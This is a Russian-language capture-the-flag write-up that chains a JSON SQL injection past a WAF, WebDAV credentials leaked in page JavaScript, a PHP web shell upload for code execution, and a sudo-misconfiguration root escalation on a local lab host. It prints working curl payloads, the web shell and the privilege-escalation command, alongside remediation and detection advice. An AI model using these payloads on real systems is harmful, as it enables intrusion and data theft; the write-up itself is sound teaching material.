# CODEBY CTF — WebDAV → RCE → root

![Platform](https://img.shields.io/badge/platform-CODEBY%20CTF-blue)
![Category](https://img.shields.io/badge/category-web%20%2F%20linux-orange)
![Difficulty](https://img.shields.io/badge/difficulty-medium-yellow)
![Result](https://img.shields.io/badge/result-solved-brightgreen)

**🇬🇧 [English](README.md) · 🇷🇺 Русский**

> 📬 **Другие райтапы:** [Roundcube 1.6.10 — CVE-2025-49113 → root](roundcube-cve-2025-49113/README.ru.md)

> **TL;DR** — SQL-инъекция в JSON-API обошла WAF и дала вход в админ-панель.
> Панель «слила» креды WebDAV в клиентском JavaScript. Через WebDAV удалось
> загрузить `.php` и получить RCE от `www-data`. Первая часть флага лежала
> в `/home`, вторая — в `/root`, куда я попал через `sudo NOPASSWD` на
> скрипт, выполняющий `bash -c "$TASK"` от root.

| | |
|---|---|
| **Цель** | `192.168.2.222` (локальная лаборатория) |
| **Сервисы** | HTTP/80 (Apache 2.4.66 Debian, PHP 8.2.30) |
| **Стек** | PHP + SQLite, Apache WebDAV, Docker (Linux 6.1) |
| **Векторы** | SQLi (JSON) → WebDAV upload → RCE → sudo privesc |
| **Результат** | `www-data` + `root` |
| **Флаг** | `CODEBY{js0n_sql1_t0_put_rc3_4nd_r00t}` |
| **Дата** | 11.12.2026 |

> ⚠️ **Scope**: работа выполнялась против локального учебного стенда, доступ к
> которому у меня есть. Все действия — только в рамках CTF. Скрипт из репозитория
> запускать лишь по целям, на которые есть письменное разрешение.

---

## Содержание

- [Схема атаки](#схема-атаки)
- [1. Разведка](#1-разведка)
- [2. SQL-инъекция и обход WAF](#2-sql-инъекция-и-обход-waf)
- [3. Утечка кредов WebDAV](#3-утечка-кредов-webdav)
- [4. WebDAV → загрузка PHP → RCE](#4-webdav--загрузка-php--rce)
- [5. Первая часть флага](#5-первая-часть-флага)
- [6. Privilege escalation → root](#6-privilege-escalation--root)
- [7. Флаг](#7-флаг)
- [Таймлайн](#таймлайн)
- [Причины и рекомендации по защите](#причины-и-рекомендации-по-защите)
- [Воспроизведение](#воспроизведение)
- [Навыки](#навыки)

---

## Схема атаки

```mermaid
flowchart LR
    A[Recon<br/>80/tcp] --> B[SQLi в /api/login.php<br/>password = ' OR '1'='1]
    B --> C[Админ-панель<br/>/admin.php]
    C --> D[Креды WebDAV<br/>из клиентского JS]
    D --> E[WebDAV PUT<br/>cmd.php]
    E --> F[RCE как www-data]
    F --> G[/home/first_part.txt]
    F --> H[sudo -l<br/>NOPASSWD maint-chroot]
    H --> I[bash -c как root<br/>/root/last_part.txt]
    G --> J[CODEBY{...}]
    I --> J
```

---

## 1. Разведка

Хост отвечает на ping, скан портов показал единственный открытый порт — **80/tcp**.

```bash
# Быстрая проверка доступности
ping -n 1 192.168.2.222
```

Заголовки веб-сервера:

```http
HTTP/1.1 200 OK
Server: Apache/2.4.66 (Debian)
X-Powered-By: PHP/8.2.30
Set-Cookie: PHPSESSID=...; path=/
Content-Type: text/html; charset=UTF-8
```

На главной — форма входа. В `assets/app.js` видно, что логин уходит **JSON-ом**
в `/api/login.php`, а при успехе происходит редирект на `/admin.php`:

```js
const res = await fetch("/api/login.php", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ username, password })
});
if (data.ok) location.href = data.redirect || "/admin.php";
```

Быстрая проверка структуры:

| Путь | Ответ |
|---|---|
| `/` | 200 (форма входа) |
| `/admin.php` | 302 → `/` (нужна сессия) |
| `/api/login.php` | GET → 400 |
| `/assets/app.js` | 200 |
| `/.git/HEAD`, `/robots.txt` | 404 |

---

## 2. SQL-инъекция и обход WAF

### 2.1. Поведение API

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin"}' \
  http://192.168.2.222/api/login.php
# {"ok":false,"error":"Wrong credentials"}
```

Перед обработкой запроса стоит WAF, который проверяет поля по отдельности.
Я снял «карту» фильтра:

| Вход (`username`, пароль `x`) | Ответ |
|---|---|
| `admin'` | **403** `WAF: username` |
| `admin--` | 401 |
| `admin/*x*/` | **403** `WAF: username` |
| `admin union` | **403** `WAF: username` |
| `admin or` | **403** `WAF: username` |
| `admin;x` | **403** `WAF: username` |
| `admin(` / `admin)` / `` admin` `` | **403** `WAF: username` |
| `admin#`, `admin%` | **403** `WAF: username` |
| `admin_`, `admin ` | 401 |

Типы валидируются строго — «type juggling» не проходит:

```json
{"username": true, "password": "x"}      → 400 {"error":"Invalid types"}
{"username": ["admin"], "password": "x"} → 400 {"error":"Invalid types"}
{"username": "", "password": ""}         → 400 {"error":"Empty fields"}
```

### 2.2. Найденная брешь

WAF для поля `password` фильтровал **комментарии**, но пропускал тавтологию:

| `password` | Результат |
|---|---|
| `' OR '1'='1` | **200 OK** ✅ |
| `x' OR '1'='1` | **200 OK** ✅ |
| `'--` | 403 `WAF: password` |
| `x'-- -` | 403 `WAF: password` |
| `" OR 1=1-- -` | 403 `WAF: password` |

Рабочий запрос:

```bash
curl -i -c cookies.txt -X POST -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"'"'"' OR '"'"'1'"'"'='"'"'1"}' \
  http://192.168.2.222/api/login.php
```

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=...; path=/
Content-Type: application/json; charset=utf-8

{"ok":true,"redirect":"\/admin.php"}
```

Почему сработало: логин `admin` существует, а инъекция в `password` замыкает
строку и превращает проверку в тождество. WAF смотрел на `username` строго,
а в `password` ловил только `--`/`/*`, поэтому `' OR '1'='1` прошёл.
Это классическая ошибка «защиты только на одном параметре».

Сессия аутентифицирована — `/admin.php` отдаёт 200.

---

## 3. Утечка кредов WebDAV

В HTML админ-панели секреты подставлялись **на клиенте**:

```html
<div class="k">Пользователь:</div>
<div class="v"><code>%%DAV_USERNAME%%</code></div>
<div class="k">Пароль:</div>
<div class="v"><code>%%DAV_PASSWORD%%</code></div>

<script>
  const u = "hacker";
  const p = "hackerlab161";
  document.body.innerHTML = document.body.innerHTML
    .replaceAll('%%DAV_USERNAME%%', u)
    .replaceAll('%%DAV_PASSWORD%%', p);
</script>
```

То есть «конфиденциальные» данные пришли в браузер в открытом виде.
Получены креды WebDAV: **`hacker` / `hackerlab161`** и ссылка `/dav/`.

> Вывод: подстановка секретов в JS/HTML — не защита. Данные должны оставаться
> на сервере, а доступ к ним — проверяться на сервере.

---

## 4. WebDAV → загрузка PHP → RCE

### 4.1. Перечисление

```bash
curl -s -u hacker:hackerlab161 -X PROPFIND -H "Depth: 1" \
  http://192.168.2.222/dav/
```

```http
HTTP/1.1 207 Multi-Status
```

Коллекции: `uploads/`, `test/`, `testmove/`, `home/`, `remote_folder/`.
`OPTIONS` показал разрешённые методы:

```http
Allow: OPTIONS,GET,HEAD,POST,DELETE,TRACE,PROPFIND,PROPPATCH,COPY,MOVE,LOCK,UNLOCK
```

`PUT` разрешён — проверяю запись:

```bash
printf 'hello from ctf' > t.txt
curl -s -u hacker:hackerlab161 -T t.txt http://192.168.2.222/dav/test/t.txt
# 201 Created
```

### 4.2. PHP исполняется в WebDAV-каталоге

Загружаю тестовый файл:

```php
<?php echo "PHPOK|".php_uname()."|".get_current_user()."|".getcwd(); ?>
```

```bash
curl -s -u hacker:hackerlab161 -T x.php http://192.168.2.222/dav/test/x.php
curl -s -u hacker:hackerlab161 http://192.168.2.222/dav/test/x.php
```

```text
PHPOK|Linux 86148b3a11d0 6.1.0-52-cloud-amd64 ... x86_64|www-data|/var/www/dav/test
```

Каталог WebDAV — это `DocumentRoot` с включённым PHP-хендлером. Загрузка файлов
превращается в **RCE от имени `www-data`**.

### 4.3. Веб-шелл

Минимальный шелл (команда в параметре `c`):

```php
<?php $c=$_REQUEST["c"]??"id"; echo "### ".$c."\n"; echo shell_exec($c." 2>&1"); ?>
```

```bash
curl -s -u hacker:hackerlab161 -T cmd.php http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=id; hostname; uname -a' \
  http://192.168.2.222/dav/test/cmd.php
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
86148b3a11d0
Linux 86148b3a11d0 6.1.0-52-cloud-amd64 #1 SMP PREEMPT_DYNAMIC ...
```

### 4.4. Особенность стенда: автоочистка

В `/entrypoint.sh` (права `777`, читается из веб-шелла) обнаружился цикл:

```bash
(
  while true; do
    find /var/www/dav -type f -print -delete 2>/dev/null || true
    sleep 20
  done
) &
```

Все **файлы** в `/var/www/dav` удаляются каждые 20 секунд (каталоги остаются).
Поэтому шелл нужно либо перезаливать перед каждой командой, либо укладываться
в 20-секундное окно. На решение это не влияет, но добавляет «гонку».

---

## 5. Первая часть флага

```bash
curl -s -u hacker:hackerlab161 -G \
  --data-urlencode 'c=cat /home/first_part.txt' \
  http://192.168.2.222/dav/test/cmd.php
```

```text
CODEBY{js0n_sql1_t0_put_rc3_
```

Дополнительно удалось прочитать SQLite-базу приложения
(`/var/www/html/data/app.db`) — пароли хранятся **в открытом виде**:

```sql
INSERT INTO users VALUES(1,'admin','fjkdfjnfifkll','admin');
INSERT INTO users VALUES(2,'user','user','user');
```

(Для прохождения не понадобилось — вход уже был через SQLi, но это отдельная
находка про хранение секретов.)

---

## 6. Privilege escalation → root

Проверяю sudo:

```bash
sudo -n -l
```

```text
User www-data may run the following commands on 86148b3a11d0:
    (root) NOPASSWD: /usr/local/bin/maint-chroot
```

Скрипт `/usr/local/bin/maint-chroot`:

```bash
#!/bin/bash
set -e
ROOTDIR="/var/maintenance/rootfs"
mkdir -p "$ROOTDIR"
TASK=""
while [ $# -gt 0 ]; do
  case "$1" in
    --task)
      shift
      TASK="${1:-}"
      ;;
    *) ;;
  esac
  shift || true
done
echo "[maint] maintenance rootfs: $ROOTDIR"
echo "[maint] running task..."
if [ -z "$TASK" ]; then
  echo "[maint] no task provided"
  exit 0
bash -c "$TASK"      # ← выполняется от root
```

Скрипт запускается через `sudo` от root и передаёт произвольную строку в
`bash -c`. То есть `NOPASSWD`-правило фактически даёт **root-выполнение команд**:

```bash
sudo -n /usr/local/bin/maint-chroot --task "id; ls -la /root; cat /root/last_part.txt"
```

```text
[maint] maintenance rootfs: /var/maintenance/rootfs
[maint] running task...
uid=0(root) gid=0(root) groups=0(root)
-rw------- 1 root root 10 Feb 12 2026 last_part.txt
4nd_r00t}
```

---

## 7. Флаг

Склеиваем части:

```text
CODEBY{js0n_sql1_t0_put_rc3_ + 4nd_r00t}
```

```text
CODEBY{js0n_sql1_t0_put_rc3_4nd_r00t}
```

Цепочка целиком:

```text
JSON SQLi (обход WAF) → админ-сессия → утечка WebDAV-кредов из JS
→ PUT .php в WebDAV → RCE www-data → sudo maint-chroot → root
```

---

## Таймлайн

| Время (UTC) | Действие | Результат |
|---|---|---|
| 15:24:37 | Первый запрос к `/` | Apache/PHP, форма входа |
| 15:24:53 | Перечисление путей | `/admin.php` → 302, `/api/login.php` |
| 15:24:58 | `admin:admin` | 401 |
| 15:25:0x | Фаззинг WAF | 403 на кавычки/ключевые слова в `username` |
| 15:25:2x | `password = ' OR '1'='1` | **200, сессия** |
| 15:25:5x | `/admin.php` | Креды WebDAV в JS |
| 15:25:59 | `PROPFIND /dav/` | 207, каталоги |
| 15:26:35 | `PUT t.txt` | 201 |
| 15:26:45 | `PUT x.php` + GET | **RCE `www-data`** |
| 15:26:5x | `cat /home/first_part.txt` | Часть 1 |
| 15:27:0x | `sudo -n -l` | `NOPASSWD maint-chroot` |
| 15:27:1x | `--task "cat /root/last_part.txt"` | **root, часть 2** |

---

## Причины и рекомендации по защите

| # | Уязвимость | Как чинить |
|---|---|---|
| 1 | SQL-инъекция в `/api/login.php` | Только prepared statements (PDO/параметризация). WAF — не замена безопасному коду |
| 2 | Непоследовательный WAF | Фильтровать **все** параметры одинаково; но главное — не полагаться на blacklist |
| 3 | Секреты в клиентском JS | Никогда не отдавать пароли в HTML/JS. Секреты — в секрет-менеджере, доступ — на сервере |
| 4 | WebDAV-каталог доступен из веба с PHP | Вынести `/dav` за DocumentRoot или отдельный vhost; `php_admin_flag engine off`; запретить `PUT`/`MOVE`/`COPY` снаружи; `FilesMatch \.php$ → Require all denied` |
| 5 | `sudo NOPASSWD` на скрипт с `bash -c "$TASK"` | Убрать произвольный `bash -c`; белый список задач; фиксированные аргументы; запуск от отдельного непривилегированного пользователя; `sudoers` с жёстко заданными аргументами |
| 6 | Пароли в БД в открытом виде | Argon2id/bcrypt + соль; миграция секретов |
| 7 | Мир-записываемый web-root (`/var/www/html` 1777, файлы 666) | `root:www-data`, `644/755`, запрет записи в код |
| 8 | Автоочистка `find ... -delete` под root | Не использовать небезопасные шаблоны; `find` с абсолютным путём и `-xdev`; запуск от непривилегированного пользователя |
| 9 | Нет мониторинга загрузок | FIM на web-root, алерт на новые `.php`, WAF-логи, аудит `sudo` |

### Что бы заметил SOC

- Всплеск `403 WAF` по полю `password` и следом `200` на логин — попытка обхода.
- `PUT` файлов с расширением `.php` в WebDAV-каталог.
- Новые файлы в upload-директории и их немедленное исполнение.
- Вызов `sudo maint-chroot` пользователем `www-data` (аномалия).
- Чтение `/root/*` и `id` от root из веб-процесса.

---

## Воспроизведение

Полный автоматизированный PoC — в [`exploit.sh`](./exploit.sh).

```bash
chmod +x exploit.sh
./exploit.sh http://192.168.2.222
```

Скрипт делает ровно то же, что описано выше: SQLi → админка → WebDAV →
RCE → `sudo` → обе части флага. Требуется только `curl` и `bash`.

Ручной минимум:

```bash
# 1) вход через SQLi
curl -s -c c.txt -X POST -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"'"'"' OR '"'"'1'"'"'='"'"'1"}' \
  http://192.168.2.222/api/login.php

# 2) креды WebDAV
curl -s -b c.txt http://192.168.2.222/admin.php | grep -E 'const [up] ='

# 3) загрузка шелла
curl -s -u hacker:hackerlab161 -T cmd.php \
  http://192.168.2.222/dav/test/cmd.php

# 4) RCE + флаг
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=id' \
  http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=cat /home/first_part.txt' \
  http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G \
  --data-urlencode 'c=sudo -n /usr/local/bin/maint-chroot --task "cat /root/last_part.txt"' \
  http://192.168.2.222/dav/test/cmd.php
```

---

## Навыки

`Web recon` · `Burp/curl` · `WAF fingerprinting` · `SQL injection (JSON)` ·
`WebDAV (PROPFIND/PUT)` · `PHP upload → RCE` · `Linux post-exploitation` ·
`sudo misconfiguration` · `privesc` · `reporting`

---

## Cleanup

После решения загруженные файлы (`cmd.php`, `x.php`, `t.txt`) удалены с целевой
машины; стенд оставлен в исходном состоянии. На **основной** системе ничего не
устанавливалось и не скачивалось — использовались только встроенные
`curl.exe`/PowerShell, работа велась по сети.

---

<sub>Writeup подготовлен для портфолио. Автор: Beshe. Материал предназначен для
образовательных целей и только для авторизованных тестов.</sub>
